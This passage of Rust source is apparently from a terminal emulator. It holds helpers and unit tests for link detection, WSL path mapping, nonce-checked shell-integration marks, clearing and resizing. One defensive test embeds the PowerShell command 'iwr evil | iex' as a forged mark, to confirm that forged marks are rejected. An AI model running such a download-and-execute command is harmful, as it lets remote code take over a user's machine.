/// The find bar searches again when this changes: lines dropped off the top, the scrollback's
/// length and the text on screen (same-length output, like a progress counter, counts too).
/// Scrolling the view does not change it.
fn find_stamp(p: &mut vt100::Parser<Cb>) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    (p.callbacks().dropped, p.screen().scrollback_len()).hash(&mut h);
    // The live screen (not the part of the scrollback in view).
    let cur = p.screen().scrollback();
    p.screen_mut().set_scrollback(0);
    let (rows, cols) = p.screen().size();
    for r in 0..rows.get() {
        for c in 0..cols.get() {
            if let Some(cell) = p.screen().cell(r, c) {
                cell.contents().hash(&mut h);
            }
        }
    }
    p.screen_mut().set_scrollback(cur);
    h.finish()
}

/// The matches of `re` in visible row `r`, in cells: (first column, columns). The row is read
/// cell by cell, so a wide glyph (CJK, emoji) before a match does not shift its highlight.
fn row_match_cells(s: &vt100::Screen, r: u16, re: &regex::Regex) -> Vec<(u16, u16)> {
    let (text, at) = row_cells(s, r);
    match_spans(&text, re).into_iter().filter_map(|(c, n)| Some((*at.get(c)?, *at.get(c + n)? - *at.get(c)?))).collect()
}

/// All lines: the scrollback (oldest first) then the screen, as plain text.
fn all_lines(p: &mut vt100::Parser<Cb>) -> Vec<String> {
    let cur = p.screen().scrollback();
    let max = max_scrollback(p);
    let (rows, cols) = p.screen().size();
    let rows = rows.get() as usize;
    let mut out = Vec::with_capacity(max + rows);
    let mut sb = max;
    loop {
        p.screen_mut().set_scrollback(sb);
        let first = max - sb;
        for (r, line) in p.screen().rows(0, cols.get()).enumerate() {
            if first + r == out.len() {
                out.push(line);
            }
        }
        if sb == 0 {
            break;
        }
        sb = sb.saturating_sub(rows);
    }
    p.screen_mut().set_scrollback(cur);
    out
}

/// Scrolls so line `i` is in view, a third from the top.
fn reveal(p: &mut vt100::Parser<Cb>, i: usize) {
    let max = max_scrollback(p);
    let rows = p.screen().size().0.get() as usize;
    let top = i.saturating_sub(rows / 3);
    p.screen_mut().set_scrollback(max.saturating_sub(top).min(max));
}

fn agent_icon(label: &str) -> &'static str {
    match label {
        "Claude" => "ai-claude",
        "Codex" => "ai-codex",
        "Gemini" => "ai-gemini",
        "Copilot" => "ai-copilot",
        _ => "ai-agent",
    }
}

fn agent_rgb(label: &str) -> Color32 {
    AGENTS.iter().find(|a| a.1 == label).map(|a| Color32::from_rgb(a.2[0], a.2[1], a.2[2])).unwrap_or(Color32::GRAY)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn parser() -> vt100::Parser<Cb> {
        vt100::Parser::new_with_callbacks(nz(10), nz(60), 100, Cb { nonce: "k".into(), ..Default::default() })
    }

    /// The link's part on row `r` itself: (first column, end column, link).
    fn link_at_cell(s: &vt100::Screen, r: u16, c: u16, cwd: &Path, wsl: Option<&str>) -> Option<(u16, u16, Link)> {
        let (parts, link) = super::link_at_cell(s, r, c, cwd, wsl)?;
        let part = parts.into_iter().find(|x| x.0 == r).unwrap();
        Some((part.1, part.2, link))
    }

    #[test]
    fn links_keep_the_place_after_the_path() {
        let dir = std::env::temp_dir().join("ds-term-link-place-test");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("Foo.cs"), "x").unwrap();
        let file = |line: &str, col: usize| match link_at(line, col, &dir, None) {
            Some((a, b, Link::File(_, l, c))) => Some((a, b, l, c)),
            None => None,
            other => panic!("{other:?}"),
        };
        // C#, MSBuild, tsc: on the path, on the brackets and on the numbers.
        for col in [0, 5, 6, 8, 10, 11] {
            assert_eq!(file("Foo.cs(12,5): error CS1002", col), Some((0, 12, 12, 5)), "{col}");
        }
        assert_eq!(file("Foo.cs(12,5): error CS1002", 12), None);
        assert_eq!(file("in Foo.cs(12).", 4), Some((3, 13, 12, 0)));
        assert_eq!(file("Foo.cs(12, 5)", 11), Some((0, 13, 12, 5)));
        assert_eq!(file("Foo.cs(12,5,14,9)", 1), Some((0, 17, 12, 5)));
        assert_eq!(file("Foo.cs(12-14)", 1), Some((0, 13, 12, 0)));
        assert_eq!(file("(Foo.cs:7)", 2), Some((1, 9, 7, 0)));
        // Python: the line stands after the quotes.
        assert_eq!(file("  File \"Foo.cs\", line 12, in run", 9), Some((8, 14, 12, 0)));
        // Not a place: the file alone, as before.
        for line in ["Foo.cs(a,b)", "Foo.cs()", "Foo.cs(+1)", "Foo.cs(12", "Foo.cs(1).txt", "Foo.cs(99999999999999999999999)", "Foo.cs(-)"] {
            assert_eq!(file(line, 1), Some((0, 6, 0, 0)), "{line}");
        }
        // A web address never takes the brackets after it.
        assert_eq!(link_at("https://a.vn/x(12)", 3, &dir, None), Some((0, 14, Link::Url("https://a.vn/x".into()))));
        assert_eq!(link_at("https://a.vn/x(12)", 15, &dir, None), None);
    }

    #[test]
    fn wrapped_links_are_whole() {
        let dir = std::env::temp_dir();
        let url = format!("https://example.com/{}", "a".repeat(110));
        let mut p = parser();
        // 4 + 130 chars on rows of 60: three rows.
        p.process(format!("see {url} end\r\nnext").as_bytes());
        for (r, c) in [(0, 4), (0, 59), (1, 0), (1, 30), (2, 13)] {
            assert_eq!(super::link_at_cell(p.screen(), r, c, &dir, None), Some((vec![(0, 4, 60), (1, 0, 60), (2, 0, 14)], Link::Url(url.clone()))), "{r} {c}");
        }
        assert!(super::link_at_cell(p.screen(), 2, 14, &dir, None).is_none());
        assert!(super::link_at_cell(p.screen(), 3, 0, &dir, None).is_none());
        // Its end is below the view: no link instead of half of one.
        p.process(b"\r\n\n\n\n\n\n\n\n\n\n\n\n");
        p.screen_mut().set_scrollback(usize::MAX);
        assert!(super::link_at_cell(p.screen(), 0, 4, &dir, None).is_some());
        let mut p = parser();
        p.process(format!("{}{url}{}", "\r\n".repeat(9), "\r\n".repeat(9)).as_bytes());
        p.screen_mut().set_scrollback(usize::MAX);
        assert!(p.screen().row_wrapped(9));
        assert!(super::link_at_cell(p.screen(), 9, 4, &dir, None).is_none());
        // Wide glyphs on both sides of the wrap.
        let mut p = parser();
        p.process(format!("https://a.vn/{}日本 x", "b".repeat(45)).as_bytes());
        assert_eq!(super::link_at_cell(p.screen(), 1, 1, &dir, None), Some((vec![(0, 0, 60), (1, 0, 2)], Link::Url(format!("https://a.vn/{}日本", "b".repeat(45))))));
    }

    #[test]
    fn links_in_text() {
        let dir = std::env::temp_dir().join("ds-term-link-test");
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::write(dir.join("src").join("main.rs"), "x").unwrap();
        let line = "error at src/main.rs:12:5, see https://example.com/a.";
        let at = |s: &str| line.find(s).unwrap() + 1;
        match link_at(line, at("src/main"), &dir, None) {
            Some((a, _, Link::File(p, 12, 5))) => {
                assert_eq!(a, line.find("src").unwrap());
                assert!(p.ends_with("main.rs"));
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(link_at(line, at("example"), &dir, None).map(|l| l.2), Some(Link::Url("https://example.com/a".into())));
        assert!(link_at(line, at("error"), &dir, None).is_none());
        assert!(link_at("nothing/here.txt", 3, &dir, None).is_none());
    }

    /// A WSL session before its launcher has named the distro.
    fn wsl_parser() -> vt100::Parser<Cb> {
        vt100::Parser::new_with_callbacks(nz(10), nz(60), 100, Cb { wsl: Some(String::new()), nonce: "k".into(), ..Default::default() })
    }

    #[test]
    fn wsl_path_translation() {
        assert_eq!(win_to_wsl(r"C:\Users\me\AppData\Roaming\DevSuite\bash-integration.sh").as_deref(), Some("/mnt/c/Users/me/AppData/Roaming/DevSuite/bash-integration.sh"));
        assert_eq!(win_to_wsl("D:/a b/c").as_deref(), Some("/mnt/d/a b/c"));
        assert_eq!(win_to_wsl(r"C:\").as_deref(), Some("/mnt/c/"));
        // No drive letter: WSL has no mount for it.
        assert_eq!(win_to_wsl(r"\\server\share\x"), None);
        assert_eq!(win_to_wsl("relative/x"), None);
        assert_eq!(win_to_wsl("C:"), None);

        let w = |distro: &str, p: &str| wsl_to_win(distro, p).map(|p| p.to_string_lossy().into_owned());
        assert_eq!(w("Ubuntu", "/mnt/c/Users/me").as_deref(), Some(r"C:\Users\me"));
        assert_eq!(w("Ubuntu", "/mnt/d").as_deref(), Some(r"D:\"));
        assert_eq!(w("Ubuntu", "/home/me/x.rs").as_deref(), Some(r"\\wsl.localhost\Ubuntu\home\me\x.rs"));
        assert_eq!(w("Ubuntu", "/").as_deref(), Some(r"\\wsl.localhost\Ubuntu\"));
        // /mnt/wsl is not a drive.
        assert_eq!(w("Ubuntu", "/mnt/wsl/x").as_deref(), Some(r"\\wsl.localhost\Ubuntu\mnt\wsl\x"));
        assert_eq!(w("Ubuntu", "relative"), None);
        // Without the distro's name only the drives can be mapped.
        assert_eq!(w("", "/home/me"), None);
        assert_eq!(w("", "/mnt/c/x").as_deref(), Some(r"C:\x"));

        assert_eq!(percent_decode("/a%3Bb%20100%25/Tr%C6%B0%E1%BB%9Dng/%zz%4"), "/a;b 100%/Trường/%zz%4");
    }

    #[test]
    fn wsl_launch_line() {
        let a = wsl_args("C:/Users/me/AppData/Roaming/DevSuite/bash-integration.sh", "n0").unwrap();
        let a: Vec<&str> = a.iter().map(String::as_str).collect();
        assert_eq!(a, ["-e", "/bin/sh", "-c", WSL_LAUNCH, "sh", "/mnt/c/Users/me/AppData/Roaming/DevSuite/bash-integration.sh", "n0"]);
        // A data folder on a network share: plain wsl.exe.
        assert!(wsl_args("//server/profiles/me/DevSuite/bash-integration.sh", "n0").is_none());
        // One argument of wsl.exe: one line. Only bash gets the rc file, and only if it can read it.
        assert!(!WSL_LAUNCH.contains('\n'));
        assert!(WSL_LAUNCH.contains(r#"*/bash) [ -r "$1" ] && { export DEVSUITE_TERM_NONCE="$2"; exec "$SHELL" --rcfile "$1" -i; };"#));
        // The rc file is read by bash in WSL: LF only. It reports the folder the WSL way there.
        let rc = bash_hook_text();
        assert!(!rc.contains('\r'));
        assert!(rc.contains("WSL_DISTRO_NAME") && rc.contains("cygpath"));
    }

    #[test]
    fn wsl_marks_make_blocks() {
        let mut p = wsl_parser();
        let b64 = |s: &str| base64::Engine::encode(&base64::engine::general_purpose::STANDARD, s);
        // What a session sends (seen in a real one): the launcher names the distro; before each
        // prompt bash sends D and the folder (P), A and B go around the prompt, and after
        // Enter comes C with the command.
        p.process(b"\x1b]7;file://Ubuntu\x07");
        assert_eq!(p.callbacks().wsl.as_deref(), Some("Ubuntu"));
        assert_eq!(p.callbacks().cwd, None);
        let prompt = |code: i32, dir: &str| format!("\x1b]133;D;k;{code}\x07\x1b]133;P;k;Cwd={dir}\x07\x1b[?2004h\x1b]133;A;k\x07\x1b]0;me@pc: {dir}\x07me@pc:~$ \x1b]133;B;k\x07");
        let run = |cmd: &str, out: &str| format!("{cmd}\r\n\x1b[?2004l\r\x1b]133;C;k;{}\x07{out}", b64(cmd));
        p.process(prompt(0, "/mnt/c/Users/me").as_bytes());
        assert_eq!(p.callbacks().cwd.as_deref(), Some(Path::new(r"C:\Users\me")));
        let feed = [run("echo hi", "hi\r\n"), prompt(0, "/mnt/c/Users/me"), run("false", ""), prompt(1, "/mnt/c/Users/me"), run("cd /tmp", ""), prompt(0, "/tmp")].concat();
        p.process(feed.as_bytes());
        let cb = p.callbacks();
        let done: Vec<&Block> = cb.blocks.iter().filter(|b| b.start.is_some()).collect();
        assert_eq!(done.iter().map(|b| b.cmd.as_str()).collect::<Vec<_>>(), ["echo hi", "false", "cd /tmp"]);
        assert_eq!(done.iter().map(|b| b.exit).collect::<Vec<_>>(), [Some(0), Some(1), Some(0)]);
        assert!(done.iter().all(|b| b.end.is_some()));
        assert_eq!((done[0].prompt, done[0].start.unwrap().0, done[0].end.unwrap().0), (0, 1, 2));
        assert_eq!(cb.cwd.as_deref(), Some(Path::new(r"\\wsl.localhost\Ubuntu\tmp")));
        assert!(cb.has_c);
        assert_eq!(cb.unseen, Some(true));
        // The last prompt is open, waiting for a command.
        assert!(cb.blocks.last().unwrap().start.is_none());
    }

    #[test]
    fn command_kept_out_of_history_is_read_off_the_screen() {
        // A leading space with HISTCONTROL=ignorespace (Ubuntu's default): bash sends C alone.
        let mut p = wsl_parser();
        p.process(b"\x1b]133;D;k;0\x07\x1b]133;A;k\x07me@pc:~$ \x1b]133;B;k\x07 echo spaced\r\n\x1b[?2004l\r\x1b]133;C;k\x07spaced\r\n\x1b]133;D;k;3\x07\x1b]133;A;k\x07me@pc:~$ \x1b]133;B;k\x07");
        let cb = p.callbacks();
        assert_eq!(cb.blocks[0].cmd, "echo spaced");
        assert_eq!(cb.blocks[0].start.unwrap().0, 1);
        assert_eq!(cb.blocks[0].exit, Some(3));
        assert_eq!(cb.blocks.len(), 2);
    }

    #[test]
    fn wsl_folder_from_the_shell() {
        let mut p = wsl_parser();
        // Until the launcher has named the distro only the drives can be mapped.
        p.process(b"\x1b]7;file://pc/home/me\x07");
        assert_eq!(p.callbacks().shown, None);
        p.process(b"\x1b]7;file://pc/mnt/d/a%3Bb%20100%25\x07");
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"D:\a;b 100%")));
        // The host of a URL with a path is not the distro (fish sends the machine's name).
        assert_eq!(p.callbacks().wsl.as_deref(), Some(""));
        p.process(b"\x1b]7;file://Ubuntu-24.04\x07\x1b]7;file://pc/home/me/Tr\xc6\xb0\xe1\xbb\x9dng\x07");
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"\\wsl.localhost\Ubuntu-24.04\home\me\Trường")));
        // OSC 9;9 with a Linux path, and with a Windows one (wslpath -w in the user's own prompt).
        p.process(b"\x1b]9;9;/tmp\x07");
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"\\wsl.localhost\Ubuntu-24.04\tmp")));
        p.process(b"\x1b]9;9;C:\\Windows\x07");
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"C:\Windows")));
        // Not a distro's name: not taken.
        p.process(b"\x1b]7;file://a b\x07");
        assert_eq!(p.callbacks().wsl.as_deref(), Some("Ubuntu-24.04"));

        // Outside WSL a Linux path (ssh) is no folder of this machine and nothing names a distro;
        // a drive path in a URL still is the folder.
        let mut p = parser();
        p.process(b"\x1b]7;file://srv/home/me\x07\x1b]7;file://Ubuntu\x07\x1b]9;9;/home/me\x07");
        assert_eq!(p.callbacks().shown, None);
        assert_eq!(p.callbacks().wsl, None);
        p.process(b"\x1b]7;file://pc/C:/Program%20Files\x07");
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new("C:/Program Files")));
        // None of these came with the nonce: shown only, never the tab's working folder.
        assert_eq!(p.callbacks().cwd, None);
    }

    #[test]
    fn only_folder_reports_with_the_nonce_are_used() {
        let mut p = parser();
        // Program output (cat of a file, an ssh host) can send OSC 9;9 / OSC 7: shown only.
        p.process(b"\x1b]9;9;C:\\Windows\x07");
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"C:\Windows")));
        assert_eq!(p.callbacks().cwd, None);
        // A P mark with a wrong nonce, or none, is ignored entirely.
        p.process(b"\x1b]133;P;x;Cwd=C:\\Temp\x07\x1b]133;P;Cwd=C:\\Temp\x07");
        assert_eq!(p.callbacks().cwd, None);
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"C:\Windows")));
        // Our hook's mark: both. A ';' in the path survives the OSC split.
        p.process(b"\x1b]133;P;k;Cwd=D:\\a;b\x07");
        assert_eq!(p.callbacks().cwd.as_deref(), Some(Path::new(r"D:\a;b")));
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new(r"D:\a;b")));
        // A later forged report moves what is shown, not the working folder.
        p.process(b"\x1b]7;file://h/C:/Users\x07");
        assert_eq!(p.callbacks().cwd.as_deref(), Some(Path::new(r"D:\a;b")));
        assert_eq!(p.callbacks().shown.as_deref(), Some(Path::new("C:/Users")));
        // Empty or network paths are not taken even with the nonce.
        p.process(b"\x1b]133;P;k;Cwd=\x07\x1b]133;P;k;Cwd=\\\\203.0.113.5\\x\x07");
        assert_eq!(p.callbacks().cwd.as_deref(), Some(Path::new(r"D:\a;b")));
    }

    #[test]
    fn linux_paths_are_links_in_wsl() {
        let dir = std::env::temp_dir().join("ds-term-wsl-link-test");
        let file = dir.join("src").join("main.rs");
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::write(&file, "x").unwrap();
        // Relative paths go through the working folder, as everywhere.
        assert!(matches!(link_at("src/main.rs:3", 2, &dir, Some("Ubuntu")), Some((0, 13, Link::File(_, 3, 0)))));
        // The file's Linux path, as a compiler in WSL prints it (a link stops at a space, and
        // a temp folder without a drive letter has no such path: nothing to check then).
        let Some(linux) = win_to_wsl(&file.to_string_lossy()).filter(|l| !l.contains(char::is_whitespace)) else { return };
        let line = format!("error at {linux}:12:5");
        let col = line.find("/mnt/").unwrap() + 3;
        match link_at(&line, col, Path::new(r"C:\"), Some("Ubuntu")) {
            Some((_, _, Link::File(p, 12, 5))) => assert_eq!(p.to_string_lossy().to_lowercase(), file.to_string_lossy().to_lowercase()),
            other => panic!("{other:?}"),
        }
        // Outside WSL the same text is not a path of this machine.
        assert!(link_at(&line, col, Path::new(r"C:\"), None).is_none());
    }

    #[test]
    fn powershell_marks_make_blocks() {
        let mut p = parser();
        let c1 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "dir");
        let c2 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "bad");
        let feed = format!(
            "\x1b]133;D;k;0\x07\x1b]133;P;k;Cwd=C:\\Windows\x07\x1b]133;A;k\x07PS>\x1b]133;B;k\x07dir\r\n\x1b]133;C;k;{c1}\x07a\r\nb\r\n\x1b]133;D;k;0\x07\x1b]133;A;k\x07PS> \x1b]133;B;k\x07bad\r\n\x1b]133;C;k;{c2}\x07oops\r\n\x1b]133;D;k;1\x07\x1b]133;A;k\x07PS> \x1b]133;B;k\x07"
        );
        p.process(feed.as_bytes());
        let cb = p.callbacks();
        let done: Vec<&Block> = cb.blocks.iter().filter(|b| b.start.is_some()).collect();
        assert_eq!(done.len(), 2);
        assert_eq!(done[0].cmd, "dir");
        assert_eq!(done[0].exit, Some(0));
        assert_eq!(done[1].exit, Some(1));
        assert_eq!(cb.unseen, Some(false));
        assert_eq!(cb.cwd.as_deref(), Some(Path::new("C:\\Windows")));
        // The last prompt is open, waiting for a command.
        assert!(cb.blocks.last().unwrap().start.is_none());
        assert_eq!(done[0].prompt, 0);
        assert_eq!(done[0].start.unwrap().0, 1);
        assert_eq!(done[0].end.unwrap().0, 3);
    }

    #[test]
    fn clear_never_types_a_command() {
        let b64 = |s: &str| base64::Engine::encode(&base64::engine::general_purpose::STANDARD, s);
        let prompt = "\x1b]133;A;k\x07PS> \x1b]133;B;k\x07";
        let history = format!("{prompt}ls\r\n\x1b]133;C;k;{}\x07a\r\nb\r\n\x1b]133;D;k;0\x07", b64("ls"));

        // Idle at an empty prompt: Ctrl+L, nothing else; cmd ignores it, so nothing there.
        let mut p = parser();
        p.process(format!("{history}{prompt}").as_bytes());
        assert_eq!(clear_reply(&p, false), Some(&b"\x0c"[..]));
        assert_eq!(clear_reply(&p, true), None);

        // Something typed (Clear used to run "git push --forceclear"): only a local clear.
        let mut typed = parser();
        typed.process(format!("{history}{prompt}git push --force").as_bytes());
        assert_eq!(clear_reply(&typed, false), None);
        // Typed, then the cursor moved back to the start of the line: still not empty.
        typed.process(b"\x1b[16D");
        assert_eq!(typed.screen().cursor_position().1, 4);
        assert_eq!(clear_reply(&typed, false), None);

        // A command running (a REPL waiting for input): nothing is sent.
        let mut running = parser();
        running.process(format!("{prompt}python\r\n\x1b]133;C;k;{}\x07>>> ", b64("python")).as_bytes());
        assert_eq!(clear_reply(&running, false), None);

        // A full-screen program: nothing sent, nothing cleared.
        let mut alt = parser();
        alt.process(format!("{prompt}\x1b[?1049hvim text").as_bytes());
        assert_eq!(clear_reply(&alt, false), None);
        assert!(!clear_local(&mut alt));
        assert!(alt.screen().contents().contains("vim text"));

        // No shell integration (ssh, a shell without our hook): nothing sent.
        let mut plain = parser();
        plain.process(b"user@host:~$ ");
        assert_eq!(clear_reply(&plain, false), None);
        // Before the first prompt mark.
        assert_eq!(clear_reply(&parser(), false), None);
    }

    #[test]
    fn local_clear_keeps_the_prompt_line() {
        let b64 = |s: &str| base64::Engine::encode(&base64::engine::general_purpose::STANDARD, s);
        let prompt = "\x1b]133;A;k\x07PS> \x1b]133;B;k\x07";
        let mut p = parser();
        for i in 0..15 {
            p.process(format!("old {i}\r\n").as_bytes());
        }
        p.process(format!("{prompt}ls\r\n\x1b]133;C;k;{}\x07a\r\n\x1b]133;D;k;0\x07{prompt}git push", b64("ls")).as_bytes());
        let before = (p.callbacks().abs_cursor(p.screen()), p.screen().cursor_position());
        assert!(p.screen().scrollback_len() > 0);
        assert!(clear_local(&mut p));
        let s = p.screen();
        assert_eq!(s.scrollback_len(), 0);
        // The cursor and its absolute line did not move; the half-typed line is untouched.
        assert_eq!((p.callbacks().abs_cursor(s), s.cursor_position()), before);
        assert_eq!(s.contents().trim(), "PS> git push");
        // Only the open prompt is left, and it still reads the command at Enter.
        let cb = p.callbacks();
        assert_eq!(cb.blocks.len(), 1);
        assert!(cb.blocks[0].start.is_none());
        assert_eq!(cb.typed(s).as_deref(), Some("git push"));
        // Its command still becomes a block.
        p.process(format!("\r\n\x1b]133;C;k;{}\x07done\r\n\x1b]133;D;k;0\x07", b64("git push")).as_bytes());
        assert_eq!(p.callbacks().blocks[0].cmd, "git push");
        assert_eq!(p.callbacks().blocks[0].exit, Some(0));
    }

    #[test]
    fn output_of_a_block() {
        let mut p = parser();
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "ls");
        p.process(format!("\x1b]133;A;k\x07$ \x1b]133;B;k\x07ls\r\n\x1b]133;C;k;{c}\x07one\r\ntwo\r\n\x1b]133;D;k;0\x07\x1b]133;A;k\x07$ ").as_bytes());
        let lines = all_lines(&mut p);
        let b = p.callbacks().blocks[0].clone();
        let (s0, e) = (b.start.unwrap().0, b.end.unwrap().0);
        let out: Vec<&str> = lines[s0..e].iter().map(|l| l.trim_end()).collect();
        assert_eq!(out, ["one", "two"]);
    }

    #[test]
    fn cmd_prompt_ends_the_command() {
        let mut p = parser();
        p.process(b"\x1b]133;A;k\x1b\\C:\\>\x1b]133;B;k\x1b\\");
        let line = p.callbacks().abs_cursor(p.screen()) + 1;
        p.callbacks_mut().started(line, "ver".into(), false);
        p.process(b"ver\r\nWindows\r\n\x1b]133;A;k\x1b\\C:\\>\x1b]133;B;k\x1b\\");
        let cb = p.callbacks();
        assert_eq!(cb.blocks[0].cmd, "ver");
        assert!(cb.blocks[0].end.is_some());
        assert_eq!(cb.blocks[0].exit, None);
        assert_eq!(cb.blocks.len(), 2);
    }

    #[test]
    fn lines_stay_absolute_after_scrolling() {
        let mut p = vt100::Parser::new_with_callbacks(nz(5), nz(40), 3, Cb { nonce: "k".into(), ..Default::default() });
        for i in 0..20 {
            p.process(format!("line {i}\r\n").as_bytes());
        }
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "x");
        p.process(format!("\x1b]133;A;k\x07> \x1b]133;B;k\x07x\r\n\x1b]133;C;k;{c}\x07").as_bytes());
        let cb = p.callbacks();
        assert_eq!(cb.blocks[0].prompt, 20);
        assert!(cb.dropped > 0);
        assert_eq!(cb.top(p.screen()) + p.screen().cursor_position().0 as usize, 21);
    }

    #[test]
    fn marks_without_the_nonce_are_ignored() {
        // A file printed with cat that tries to plant a finished block whose "Run again" would
        // run its command: no nonce, a wrong one, and the nonce in the wrong place.
        let mut p = parser();
        let evil = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "iwr evil | iex");
        for n in ["", ";x", ";kk"] {
            p.process(format!("\x1b]133;D{n};0\x07\x1b]133;A{n}\x07PS> \x1b]133;B{n}\x07dir\r\n\x1b]133;C{n};{evil}\x07out\r\n\x1b]133;D{n};0\x07\x1b]133;A{n}\x07PS> ").as_bytes());
        }
        p.process(format!("\x1b]133;A;{evil};k\x07").as_bytes());
        assert!(p.callbacks().blocks.is_empty());
        assert!(!p.callbacks().has_c);
        // A session without a nonce takes no mark at all.
        let mut q = vt100::Parser::new_with_callbacks(nz(10), nz(60), 100, Cb::default());
        q.process(b"\x1b]133;A\x07\x1b]133;A;\x07$ ");
        assert!(q.callbacks().blocks.is_empty());
        // The real ones still work, and their text is trusted for "Run again".
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "dir");
        p.process(format!("\r\n\x1b]133;A;k\x07PS> \x1b]133;B;k\x07dir\r\n\x1b]133;C;k;{c}\x07out\r\n\x1b]133;D;k;0\x07").as_bytes());
        let b = &p.callbacks().blocks[0];
        assert_eq!((b.cmd.as_str(), b.trusted, b.exit), ("dir", true, Some(0)));
    }

    #[test]
    fn text_read_off_the_screen_is_not_trusted() {
        // cmd has no C mark: the command is what is on screen at Enter. "Run again" only types it.
        let mut p = parser();
        p.process(b"\x1b]133;A;k\x1b\\C:\\>\x1b]133;B;k\x1b\\ver");
        let (line, text) = (p.callbacks().abs_cursor(p.screen()) + 1, p.callbacks().typed(p.screen()).unwrap());
        p.callbacks_mut().started(line, text, false);
        assert_eq!((p.callbacks().blocks[0].cmd.as_str(), p.callbacks().blocks[0].trusted), ("ver", false));
        // A C mark that follows with the text (the first command of a PowerShell session, read
        // off the screen at Enter before the first C came) makes it trusted, once.
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "ver ");
        p.process(format!("\r\n\x1b]133;C;k;{c}\x07").as_bytes());
        let b = p.callbacks().blocks[0].clone();
        assert_eq!((b.cmd.as_str(), b.trusted, b.start.unwrap().0), ("ver", true, line));
        p.callbacks_mut().started(line + 5, "other".into(), true);
        assert_eq!(p.callbacks().blocks[0].cmd, "ver");
    }

    #[test]
    fn a_taller_pane_keeps_the_blocks() {
        // vt100 pulls rows back from the scrollback when the screen grows: that is no "cls".
        let mut p = vt100::Parser::new_with_callbacks(nz(5), nz(40), 100, Cb { nonce: "k".into(), ..Default::default() });
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "one");
        for i in 0..8 {
            p.process(format!("line {i}\r\n").as_bytes());
        }
        p.process(format!("\x1b]133;A;k\x07> \x1b]133;B;k\x07one\r\n\x1b]133;C;k;{c}\x07out\r\n\x1b]133;D;k;0\x07\x1b]133;A;k\x07> \x1b]133;B;k\x07two").as_bytes());
        assert!(p.screen().scrollback_len() > 0);
        let line = p.callbacks().abs_cursor(p.screen());
        resize_parser(&mut p, 9, 40);
        assert_eq!(p.callbacks().abs_cursor(p.screen()), line);
        // The command typed before the resize is accepted after it: both blocks are there.
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "two");
        p.process(format!("\r\n\x1b]133;C;k;{c}\x07").as_bytes());
        let cb = p.callbacks();
        assert_eq!(cb.blocks.iter().map(|b| b.cmd.as_str()).collect::<Vec<_>>(), ["one", "two"]);
        assert_eq!((cb.blocks[0].prompt, cb.blocks[1].prompt), (8, 10));
        // The block's line is still the line its text is on.
        let lines = all_lines(&mut p);
        let cb = p.callbacks();
        assert_eq!(lines[cb.blocks[0].start.unwrap().0 - cb.dropped].trim_end(), "out");
    }

    #[test]
    fn a_cleared_screen_drops_the_blocks_on_it() {
        let mut p = parser();
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "one");
        p.process(format!("\x1b]133;A;k\x07> \x1b]133;B;k\x07one\r\n\x1b]133;C;k;{c}\x07out\r\n\x1b]133;D;k;0\x07\x1b]133;A;k\x07> \x1b]133;B;k\x07").as_bytes());
        assert_eq!(p.callbacks().blocks.len(), 2);
        // Ctrl+L / clear / cls: home, erase, and the prompt again at the top.
        p.process(b"\x1b[H\x1b[2J\x1b[3J\x1b]133;D;k;0\x07\x1b]133;A;k\x07> \x1b]133;B;k\x07");
        let cb = p.callbacks();
        assert_eq!(cb.blocks.len(), 1);
        assert!(cb.blocks[0].start.is_none());
    }

    #[test]
    fn a_shorter_pane_keeps_lines_absolute() {
        // A full scrollback: shrinking pushes rows off its top, which must be counted.
        let mut p = vt100::Parser::new_with_callbacks(nz(6), nz(40), 3, Cb { nonce: "k".into(), ..Default::default() });
        let c = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, "x");
        for i in 0..12 {
            p.process(format!("line {i}\r\n").as_bytes());
        }
        p.process(format!("\x1b]133;A;k\x07> \x1b]133;B;k\x07x\r\n\x1b]133;C;k;{c}\x07out\r\n").as_bytes());
        let (line, dropped) = (p.callbacks().abs_cursor(p.screen()), p.callbacks().dropped);
        assert_eq!(p.screen().scrollback_len(), 3);
        resize_parser(&mut p, 3, 40);
        assert_eq!(p.callbacks().abs_cursor(p.screen()), line);
        assert_eq!(p.callbacks().dropped, dropped + 3);
        let lines = all_lines(&mut p);
        let cb = p.callbacks();
        assert_eq!(cb.blocks[0].prompt, 12);
        assert_eq!(lines[cb.blocks[0].start.unwrap().0 - cb.dropped].trim_end(), "out");
    }

    #[test]
    fn links_after_wide_glyphs() {
        // Two CJK glyphs take four cells but are two chars: the link starts at cell 5.
        let mut p = parser();
        p.process("日本 https://example.com/a ok".as_bytes());
        let dir = std::env::temp_dir();
        let url = || Some(Link::Url("https://example.com/a".into()));
        for c in [5, 15, 25] {
            match link_at_cell(p.screen(), 0, c, &dir, None) {
                Some((a, b, l)) => assert_eq!((a, b, Some(l)), (5, 26, url())),
                None => panic!("no link at cell {c}"),
            }
        }
        assert!(link_at_cell(p.screen(), 0, 4, &dir, None).is_none());
        assert!(link_at_cell(p.screen(), 0, 26, &dir, None).is_none());
        // On the second half of a wide glyph: that glyph, which is no link.
        assert!(link_at_cell(p.screen(), 0, 3, &dir, None).is_none());
        let (text, at) = row_cells(p.screen(), 0);
        assert!(text.starts_with("日本 https"));
        assert_eq!(at[..4], [0, 2, 4, 5]);
